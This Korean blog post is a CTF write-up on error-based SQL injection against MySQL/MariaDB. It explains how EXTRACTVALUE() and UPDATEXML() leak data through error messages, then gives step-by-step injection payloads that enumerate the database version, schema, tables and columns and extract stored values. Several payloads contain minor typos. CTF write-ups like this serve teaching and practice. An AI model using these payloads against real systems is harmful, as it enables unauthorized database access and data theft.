---
title: "[WEB] Error-Based SQL Injection"
date: 2026-10-14 16:40:45 +0900
---

이번에 만든 교내 CTF 문제를 풀며.

Error-Based SQLI - DB가 내밷는 상세 에러 메세지 안에 데이터를 노출 시켜 정보를 탈취 하는 기법

Mysql / Mariadb 기준으로 공격 가이드를 작성해보려고한다

Mysql 환경에서는 주로 XML 관련 함수인 EXTRACTVALUE(), UPDATEXML() 를 사용한다.

**EXTRACTVALUE()**<br>
해당 함수는 실행될때 두 개의 인자를 받는다.<br>
첫 번째 인자(xml\_data) : 검색할 XML 본문<br>
두 번째 인자(xml\_path) : 검색할 경로

두개의 인자를 넣어 사용하는데 두 번째 인자인 XPath 경로 위치에 : (0x3a) 같은 올바르지 않은 문자와 함께 조회 쿼리를 결합해 문법 에러를 유발할 수 있다.

ex) EXTRACTVALUE(1, CONCAT(0x3a,(SELECT VERSION())))<br>
동작하는 이유 : DB가 첫 번째 인자인 1이 진짜 XML 인지 아닌지 검사하기도 전에, 두 번째 인자로 들어온 CONCAT(0x3a,(SELECT VERSION())) 를 보고 경로 문법이 틀렸기때문에 에러를 밷어낸다.<br>
(경로는 / 로 시작해야하는데 0x3a는 : 이기때문에)

**UPDATEXML()** <br>
첫 번째 인자(target\_xml) : 수정할 대상 XML<br>
두 번째 인자(xpath\_expr) : 수정할 위치 경로<br>
세 번째 인자(new\_xml) : 새로 바꿀 XML 내용

EXTRACTVALUE 와 같은 이유로 두번째 인자에들어가는 경로가 올바르지 않아서 에러나 나타난다.

ex)UPDATEXML(1, CONCAT(0x3a,(SELECT VERSION()),'1') <br>
(SELECT VERSION())) 를 보고 경로 문법이 틀렸기때문에 에러를 밷어낸다.<br>
(경로는 / 로 시작해야하는데 0x3a는 : 이기때문에)

\[문제풀이\]<br>
Step 1. 먼저 해당 로그인이나 검색 페이지에서 에러를 밷는지 에러를 밷는다면 어떤 에러를 밷는지 확인을한다<br>
&nbsp;\- admin'--&nbsp; 또는&nbsp; '-- 을 통해서 에러를 유발하고 메세지를 확인한다 이때 sqli 공격이 성공한다면 index나 전체의 검색결과가 나온다.

Step 2. 만약 수상한 에러를 확인했다면 어떤 DB를 사용하는지 에러메세지를 통해 알아내야한다.<br>
&nbsp;\- ***admim' and EXTRACTVALUE(1, CONCAT(0x3a, (SELECT VERSION())))--***

Step 3. 어떤 DB를 사용하는지 특정했다면 **DB 이름**을 알아낸다.<br>
&nbsp;\- ***admim' and EXTRACTVALUE(1, CONCAT(0x3a, (SELECT DATABASE())))--***

Step 4. DB 명을 알아냈다면 어떤 **테이블**이 있는지 알아낸다.<br>
&nbsp;\- ***admim' and EXTRACTVALUE(1, CONCAT(0x3a, (SELECT GROUP\_CONCAT(table\_name) form information\_schema.tables where table\_schema = '\<DB\_NAME\>')))--*** <br>
EXTRACTVALUE는 DB 행을 하나만 표기하기때문에 GROUP\_CONCAT을 통해 테이블을 하나의 행으로 합쳐 누락되는 테이블 없이 전체 확인 가능

Step 5. 수상한 테이블을 발견했다면 해당 테이블의 칼럼을 알아낸다.<br>
\- ***admin' AND EXTRACTVALUE(1, CONCAT(0x3a, (SELECT GROUP\_CONCAT(column\_name) FROM information\_schema.columns WHERE table\_name = '\<TABLE\_NAME\>')))--***

Step 5-1. 메세지 제한으로 칼럼이 잘려나오는 경우 LIMIT, OFFSET을 통해 마지막 칼럼을 뽑아낸다.<br>
***\- admin' AND EXTRACTVALUE(1, CONCAT(0x3a, (SELECT column\_name FROM information\_schema.columns WHERE table\_name = ' \<TABLE\_NAME\> ') limit 1 OFFSET 8))--***

Step 6.<br>
\- ***admin' AND EXTRACTVALUE(1,CONCAT(0x3a,(SELECT \<column\_name\> from \<table\_name\>)))--***

Step 7. 에러메시지 길이떄문에 플래그가 짤린다면 SUBSTRING 사용 <br>
***\- admin' AND EXTRACTVALUE(1, CONCAT(0x3a, (SELECT SUBSTRING(\<column\_name\>, 1, 31) FROM \<table\_name\> )))#***<br>
***\- admin' AND EXTRACTVALUE(1, CONCAT(0x3a, (SELECT SUBSTRING( \<column\_name\> , 32 ,40) FROM \<table\_name\> )))#***
